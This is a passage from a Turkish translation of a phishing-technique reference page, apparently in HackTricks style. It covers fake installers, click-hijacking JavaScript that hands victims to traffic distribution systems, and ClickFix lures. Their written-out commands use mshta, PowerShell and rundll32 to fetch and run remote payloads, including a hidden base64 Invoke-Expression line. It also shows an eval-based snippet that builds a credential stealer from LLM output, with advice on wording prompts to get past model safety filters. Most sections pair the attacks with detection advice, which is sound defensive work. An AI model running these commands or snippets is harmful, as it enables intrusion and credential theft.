3. Yükleyici tarayıcı çerezlerini ve kimlik bilgileri veritabanlarını dışarı aktarır, ardından ne dağıtılacağına *gerçek zamanlı* karar veren bir **sessiz yükleyici** indirir:
   * RAT (ör. AsyncRAT, RustDesk)
   * fidye yazılımı / silici
   * kalıcılık bileşeni (kayıt defterinde Run anahtarı + zamanlanmış görev)

### <span class="translation-source-anchor" id="hardening-tips"></span>Sıkılaştırma ipuçları
* Yeni kaydedilmiş etki alanlarını engelleyin ve e-postanın yanı sıra *arama reklamlarında* da **Gelişmiş DNS / URL Filtreleme** uygulayın.
* Yazılım kurulumunu imzalı MSI / Store paketleriyle sınırlandırın; ilke yoluyla `HTA`, `ISO`, `VBS` yürütülmesini engelleyin.
* Tarayıcıların yükleyicileri açan alt süreçlerini izleyin:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* İlk aşama yükleyicilerinin sıklıkla kötüye kullandığı LOLBin'leri araştırın (ör. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>TDS devriyle indirme düğmesi tıklamasının ele geçirilmesi
Bazı sahte yazılım portalları, görünür indirme bağlantısının `href` değerini **gerçek** GitHub/sürüm URL'sine yönlendiriyor gibi gösterirken, JavaScript ile kullanıcının **ilk** etkileşimini ele geçirip kurbanı bunun yerine bir **Trafik Dağıtım Sistemi (TDS)** zincirine yönlendirir.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Temel özellikler:
- Kanca genellikle `document` üzerinde **yakalama aşamasında** (`true`) çalışır; bu nedenle site işleyicilerinden önce tetiklenir.
- Chrome, yönlendirmeyi geçerli bir **kullanıcı hareketine** bağlı tutmak ve açılır pencere engelleyicilerini aşmayı kolaylaştırmak için genellikle `click` yerine `mousedown` kullanır.
- Bazı varyantlar önceden `about:blank` açar veya `<a target="_blank">` tıklamaları sentetik olarak oluşturur ve TDS URL'sini ancak daha sonra atar.
- Tarayıcı tarafındaki sınırlar genellikle `localStorage` içinde tutulur; bu nedenle **ilk tıklama** kötü amaçlı yazılıma gidebilirken yenilemeler/yinelemeler zararsız görünen görünür bağlantıya yönlenir.
- TDS; yönlendiren, giriş alan adı, GEO, tarayıcı/cihaz parmak izi, VPN/veri merkezi denetimleri, tıklama bağlamı ve oturum başına sayaçlara göre filtreleme yapabilir; bu da analistlerin tekrarladığı denemelerin deterministik olmamasına yol açar.

Savunma önerileri:
- **Görüntülenen** `href` ile tıklama anında oluşturulan **gerçek** gezinme hedefini karşılaştırın.
- `window.open`, `about:blank` veya sentetik bağlantı tıklamaları etrafında hem `preventDefault()` hem de `stopImmediatePropagation()` çağıran `document.addEventListener(..., true)` işleyicilerini araştırın.
- Aynı CloudFront/JS aşamasını yükleyen yeni kaydedilmiş yazılım indirme alan adlarından oluşan kümeleri, yüksek sinyalli bir SEO zehirleme/TDS örüntüsü olarak değerlendirin.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>Sahte doğrulama sayfalarındaki ClickFix + arşiv gibi görünen LOLBAS indirmeleri
Bazı TDS dalları, kurbandan aşağıdaki gibi güvenilir bir Windows ikilisini çalıştırmasını isteyen sahte bir doğrulama sayfasında (Cloudflare/IUAM tarzı) sonlanır:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe`, URL `.7z` arşivi gibi görünse bile **yanıtın başındaki HTA/VBScript'i** çalıştırır; eklenen arşiv verileri tamamen bir aldatmaca olabilir.
- Devamındaki aşamalar çoğunlukla dosya türü hakkında yanıltmaya devam eder (`.rtf` ile PowerShell, `.asar` ile Python, dolgulu ikililer içeren ZIP'ler) ve ardından **elle PE eşleme / bellekte yürütme** aşamasına geçer.
- Bu zincirlerden birine müdahale ediyorsanız **ilk başarılı çalıştırmaya ait ağ + bellek verilerini** koruyun: sonraki tekrar denemeler yalnızca zararsız bir yükleyici/SFX yolunu gösterebilir veya yükün/anahtarın serbest bırakılması özgün TDS oturumuna bağlı olduğundan başarısız olabilir.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix DLL dağıtım taktikleri (sahte CERT güncellemesi)
* Yem: adım adım “düzeltme” talimatlarını gösteren bir **Güncelle** düğmesi bulunan, ulusal CERT duyurusunun klonlanmış bir kopyası. Kurbanlara, DLL'yi indirip `rundll32` aracılığıyla çalıştıran bir toplu iş dosyası çalıştırmaları söylenir.<sup>[[12]](#references)</sup>
* Gözlemlenen tipik toplu iş zinciri:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` yükü `%TEMP%` konumuna bırakır; kısa bir bekleme ağ gecikmelerini gizler, ardından `rundll32` dışa aktarılan giriş noktasını çağırır (`notepad`).
* DLL, ana bilgisayarın kimliğini bildirir ve birkaç dakikada bir C2'yi yoklar. Uzaktan gönderilen görevler, gizli olarak ve ilke atlatmayla yürütülen **base64 kodlu PowerShell** biçiminde gelir:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Bu, C2 esnekliğini korur (sunucu DLL'yi güncellemeden görevleri değiştirebilir) ve konsol pencerelerini gizler. Birlikte `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression` kullanan `rundll32.exe` alt süreçlerini başlatan PowerShell süreçlerini araştırın.
* Savunmacılar, DLL yüklendikten sonra `...page.php?tynor=<COMPUTER>sss<USER>` biçimindeki HTTP(S) geri aramalarını ve 5 dakikalık yoklama aralıklarını arayabilir.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>RTB aracılığıyla görüntüleme tetiklemeli kötü amaçlı reklamcılık

Tıklama gerektiren sponsorlu bir arama sonucunun aksine, bir RTB reklamı; reklam öğesi bir web sitesinde veya uygulamada görüntülendiğinde üçüncü taraf JavaScript'i yükleyebilir. Citizen Lab, reklam etiketlerinin reklam kimliklerini kullanarak ayrı bir karar sunucusunu çağırdığını gözlemledi. Gösterimlerin çoğu boş yanıt aldı; seçili gösterimler JavaScript almış olabilir. Bu nedenle, yeniden oynatma sırasında zararsız bir yanıt alınması her görüntüleyicinin aynı içeriği aldığı anlamına gelmez.<sup>[[14]](#references)</sup>

Bu, başlı başına bir istismar değil, bir **sunum mekanizmasıdır**: reklam oluşturma bağlamında JavaScript çalıştırılması casus yazılımı otomatik olarak yüklemez. Temel tarayıcı veya işletim sistemi istismarı açıklanmadığından, tek başına bir reklam gösterimi ya da karar sunucusu isteği bulaşmanın kanıtı değildir. RTB hedeflemesinin tanımlayıcı bağlantısı boyutu hakkında bilgi için bkz. [Tehdit Modellemesi ve Kimlik Ayrıştırma](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Yapay Zekâyla Geliştirilmiş Oltalama Operasyonları
Saldırganlar artık tamamen kişiselleştirilmiş tuzaklar ve gerçek zamanlı etkileşim için **LLM ve ses klonlama API’lerini** zincirleme kullanıyor.

| Katman | Tehdit aktörlerinin kullanım örneği |
|-------|-----------------------------|
|Otomasyon|Rastgeleleştirilmiş ifadeler ve izleme bağlantılarıyla 100 binden fazla e-posta / SMS oluşturup gönderme.|
|Üretken Yapay Zekâ|Kamuya açık şirket birleşme ve devralmalarına, sosyal medyadaki iç şakalara atıfta bulunan *kişiye özel* e-postalar hazırlama; geri arama dolandırıcılığında CEO’nun sesini derin sahtekârlıkla taklit etme.|
|Ajan Tabanlı Yapay Zekâ|Alan adlarını özerk biçimde kaydetme, açık kaynak istihbaratını tarama, kurban tıkladığında ancak kimlik bilgilerini göndermediğinde sonraki aşama e-postalarını hazırlama.|

**Savunma:**  
• Güvenilmeyen otomasyon tarafından gönderilen iletileri (ARC/DKIM anormallikleri aracılığıyla) vurgulayan **dinamik banner’lar** ekleyin.  
• Yüksek riskli telefon talepleri için **ses biyometrisine dayalı doğrulama ifadeleri** kullanın.  
• Farkındalık programlarında yapay zekâ tarafından oluşturulan tuzakları sürekli simüle edin; statik şablatların artık hükmü kalmadı.

Ayrıca bkz. — kimlik bilgilerini ele geçirmeye yönelik oltalama için ajan tabanlı tarayıcıların kötüye kullanımı:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Ayrıca bkz. — sırların envanterini çıkarma ve tespit amacıyla yerel CLI araçlarının ve MCP’nin yapay zekâ ajanları tarafından kötüye kullanımı:

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Oltalama JavaScript’inin LLM yardımıyla çalışma anında oluşturulması (tarayıcı içi kod üretimi)

Saldırganlar zararsız görünen HTML gönderebilir ve ardından JavaScript istemek için **güvenilir bir LLM API’sine** başvurarak **veri hırsızını çalışma anında oluşturup** tarayıcıda çalıştırabilir (ör. `eval` veya dinamik `<script>`).<sup>[[8]](#references)</sup>

1. **Gizleme aracı olarak istem:** dışarı veri aktarma URL’lerini/Base64 dizelerini istemde kodlayın; güvenlik filtrelerini aşmak ve halüsinasyonları azaltmak için ifadeleri yineleyin.
2. **İstemci tarafı API çağrısı:** yükleme sırasında JS, herkese açık bir LLM’yi (Gemini/DeepSeek vb.) veya CDN proxy’sini çağırır; statik HTML’de yalnızca istem/API çağrısı bulunur.
3. **Oluştur ve çalıştır:** yanıtı birleştirip çalıştırın (her ziyarette polimorfik):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Kimlik avı/veri sızdırma:** Oluşturulan kod, tuzağı kişiselleştirir (ör. LogoKit belirteci ayrıştırma) ve kimlik bilgilerini istemde gizlenen uç noktaya gönderir.

**Kaçınma özellikleri**
- Trafik, bilinen LLM etki alanlarına veya itibarlı CDN proxy'lerine yönelir; bazen arka uçla WebSocket üzerinden iletişim kurar.
- Statik yük yoktur; kötü amaçlı JS yalnızca sayfa işlendikten sonra bulunur.
- Belirlenimci olmayan üretimler, her oturumda **benzersiz** bilgi hırsızları oluşturur.

**Tespit fikirleri**
- JS etkinleştirilmiş sanal alanlar çalıştırın; LLM yanıtlarından kaynaklanan **çalışma zamanında `eval`/dinamik betik oluşturma** davranışlarını işaretleyin.
- LLM API'lerine yapılan ön uç POST isteklerini ve hemen ardından döndürülen metin üzerinde `eval`/`Function` kullanımını araştırın.
- İstemci trafiğinde izin verilmeyen LLM etki alanlarının ardından kimlik bilgisi POST'ları görülmesi durumunda uyarı verin.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA Yorgunluğu / Push Bombardımanı Varyantı – Zorla Sıfırlama
Operatörler, klasik push bombardımanının yanı sıra yardım masası görüşmesi sırasında kolayca **yeni bir MFA kaydı yapılmasını zorlar** ve kullanıcının mevcut belirtecini geçersiz kılar. Sonraki oturum açma istemleri kurbana meşru görünür.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

**`deleteMFA` + `addMFA`** işlemlerinin **aynı IP'den birkaç dakika içinde** gerçekleştiği AzureAD/AWS/Okta olaylarını izleyin.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Pano Ele Geçirme / Pastejacking

Saldırganlar, ele geçirilmiş veya benzer yazımlı sahte bir web sayfası üzerinden kurbanın panosuna sessizce kötü amaçlı komutlar kopyalayabilir ve ardından kullanıcıyı bunları **Win + R**, **Win + X** veya bir terminal penceresine yapıştırmaya kandırarak herhangi bir indirme ya da ek olmadan keyfi kod çalıştırabilir.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobil Kimlik Avı ve Kötü Amaçlı Uygulama Dağıtımı (Android ve iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>QR koduyla sosyal mühendislik üzerinden WhatsApp cihaz bağlama saldırısı
* Bir tuzak sayfası (ör. sahte bakanlık/CERT “kanalı”), WhatsApp Web/Masaüstü QR kodu görüntüler ve kurbana bunu taramasını söyleyerek saldırganı sessizce **bağlı cihaz** olarak ekler.<sup>[[12]](#references)</sup>
* Saldırgan, oturum kaldırılana kadar sohbetleri ve kişileri hemen görebilir. Kurbanlar daha sonra “yeni cihaz bağlandı” bildirimi görebilir; savunma ekipleri, güvenilmeyen QR sayfalarının ziyaret edilmesinden kısa süre sonra gerçekleşen beklenmedik cihaz bağlama olaylarını araştırabilir.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Tarayıcılardan/sanal alanlardan kaçınmak için mobil cihaz koşuluna bağlı kimlik avı
Operatörler, masaüstü tarayıcıların son sayfalara ulaşmasını önlemek için kimlik avı akışlarını giderek daha fazla basit bir cihaz denetiminin arkasına gizliyor. Yaygın bir yöntem, dokunmatik giriş destekleyen bir DOM olup olmadığını sınayan ve sonucu bir sunucu uç noktasına gönderen küçük bir betiktir; mobil olmayan istemciler HTTP 500 (veya boş bir sayfa) alırken mobil kullanıcılara akışın tamamı sunulur.<sup>[[7]](#references)</sup>

En basit istemci parçacığı (tipik mantık):

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js` mantığı (basitleştirilmiş):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Sıklıkla gözlemlenen sunucu davranışı:
- İlk yükleme sırasında bir oturum çerezi ayarlar.
- `POST /detect {"is_mobile":true|false}` isteğini kabul eder.
- `is_mobile=false` olduğunda sonraki GET isteklerine 500 (veya yer tutucu) yanıtı verir; kimlik avı içeriğini yalnızca `true` olduğunda sunar.

Tehdit avcılığı ve tespit sezgisel yöntemleri:
- urlscan sorgusu: `filename:"detect_device.js" AND page.status:500`
- Web telemetrisi: `GET /static/detect_device.js` → `POST /detect` → mobil olmayanlar için HTTP 500 dizisi; meşru mobil kurban yolları, devamında HTML/JS ile 200 yanıtı verir.
- İçeriği yalnızca `ontouchstart` veya benzer cihaz denetimlerine göre sunan sayfaları engelleyin ya da incelemeye alın.

Savunma ipuçları:
- Gizlenmiş içeriği ortaya çıkarmak için tarayıcıları mobil benzeri parmak izleriyle ve JS etkin olarak çalıştırın.
- Yeni kaydedilmiş alan adlarında `POST /detect` isteğini izleyen şüpheli 500 yanıtları için uyarı oluşturun.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Sahte mülakatlarda sunucu denetimli kamera kontrolleri

Sahte bir mülakat portalı, kamera arızasını sözde bir sürücüyü yükleme gerekçesi olarak gösterebilir. Bir portalda Başlat düğmesi, `driverStatus` değerini hesaba sunucudan sağlanan biçimiyle okuyup **ardından** `navigator.mediaDevices.getUserMedia()` işlevini çağırıyordu. Durum sıfır olduğunda kamera isteğini atlıyor, altı saniye boyunca bir kontrol durumu gösteriyor ve ardından bir uyumluluk hatası veriyordu. Gerçek kamera isteği, yalnızca sürücüyü yüklemiş olarak işaretlenen hesaplar için yapılıyordu. Video isteğe bağlıydı; dolayısıyla hata teknik bir ön koşul değil, bir tuzaktı.<sup>[[15]](#references)</sup>

Hata, adayları “önerilen VS Code yapılandırması” sayfasına yönlendiriyordu. Bu sayfa, tarayıcının kullanıcı aracısını kullanarak platforma özgü bir indirme seçiyor ve adaya bunu yerel olarak çalıştırmasını söylüyordu; indirilen yükleyici bir Node yükleyicisini indirip çalıştırıyordu. Kamera sayfasını açmak tek başına kodu çalıştırmıyordu. Aynı işe alım sürecinde ayrıca bir [derleme zamanı Tailwind eklentisi tetikleyicisi](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Kimlik Avında Kullanılan Alan Adı Varyasyonları Oluşturma (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Kimlik Avını Bulma: Araçlar ve Teknikler (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [noVNC Kullanarak Kimlik Bilgilerini Çalma ve 2FA'yı Atlatma (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [EvilnoVNC ile Oturumları Çalma ve 2FA'yı Atlatma (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Debian Wheezy'de Postfix ile DKIM Nasıl Kurulur ve Yapılandırılır (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025 Unit 42 Küresel Olay Müdahale Raporu – Sosyal Mühendislik Sürümü](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Sessiz Smishing – mobil cihazlara özel kimlik avı altyapısı ve sezgisel yöntemler (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Çalışma Zamanı Derleme Saldırılarında Yeni Ufuk: Gerçek Zamanlı Kimlik Avı JavaScript'i Oluşturmak için LLM'lerden Yararlanma](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Kimliğe Bürünme, Tıklama Kaçırma ve TDS: Bir Kötü Amaçlı Yazılım Dağıtım Ekosisteminin İç Yüzü](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Windows.com'u Bitsquatting ile Hedef Alma (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Bit çevirme ile Microsoft'un windows.com trafiğini ele geçirme (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Aşk mı? Aslında: Pakistan'daki hedefli casus yazılım kampanyasında tuzak olarak kullanılan sahte flört uygulaması](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat IoC'leri ve örnekleri](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection'ın Perde Arkası: Discover-Tech, Hedefli Reklamları Sıfır Tıklamalı Paralı Casus Yazılımlar için Nasıl Bir Dağıtım Hattına Dönüştürdü?](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog Güvenlik Araştırması - Bulaşıcı Mülakat - Enfeksiyona Bir Mülakat Kaldı](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Araştırması - Göründüğü Kadar Parlak Değil](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
